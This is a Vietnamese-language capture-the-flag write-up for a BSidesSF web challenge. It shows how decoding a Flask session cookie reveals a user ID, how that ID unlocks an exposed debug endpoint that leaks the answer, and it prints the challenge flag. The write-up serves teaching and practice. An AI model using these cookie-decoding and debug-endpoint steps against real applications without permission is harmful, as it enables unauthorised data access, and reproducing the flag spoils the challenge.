### **Write-up: Three Questions Part 3 (Web 101)**

**1. Phân tích (Analysis):**
*   Tương tự Part 2, mã nguồn HTML tiết lộ một endpoint gỡ lỗi: `<!-- debug endpoints: /debug/game-state?... -->`.
*   Tuy nhiên, việc truyền `user_id` lấy từ URL hoặc các tham số công khai vào endpoint này bị báo lỗi `Missing user_id`.
*   Ứng dụng sử dụng **Flask Session** để quản lý trạng thái người dùng.

**2. Khai thác (Exploitation):**
*   **Bước 1:** Lấy chuỗi `session` cookie từ trình duyệt.
*   **Bước 2:** Sử dụng công cụ `flask-session-cookie-manager` để giải mã (decode) cookie này mà không cần secret key (vì Flask session mặc định chỉ được ký, nội dung bên trong vẫn có thể đọc được bằng Base64 decode).
    ```bash
    python flask_session_cookie_manager3.py decode -c '<YOUR_SESSION_COOKIE>'
    ```
*   **Bước 3:** Kết quả trả về chứa ID nội bộ của người dùng: `{"_user_id":"339", ...}`.
*   **Bước 4:** Truy cập đường dẫn debug với ID vừa tìm được:
    `https://three-questions-3-xxx.challenges.bsidessf.net/debug/game-state?user_id=339`
*   **Bước 5:** Endpoint này trả về thông tin chi tiết của nhân vật bí ẩn (Character Name). Sử dụng tên này để thực hiện lệnh Guess trên giao diện chính.
    ```json
    {"character_index":0,"character_name":"Tony","character_show":"West Side Story","user_id":339}
    ```

**3. Kết quả (Result):**
*   **Character:** Tony `(Tên nhân vật có thể thay đổi mỗi lần reset)`.
*   **Flag:** `CTF{c00k13crumbsle4dth3w4y}`

**Bài học:** Lỗ hổng nằm ở việc tin tưởng dữ liệu lưu trữ trong Session (Insecure Session Management) và để lộ thông tin nhạy cảm qua các Endpoint Debug (Information Disclosure).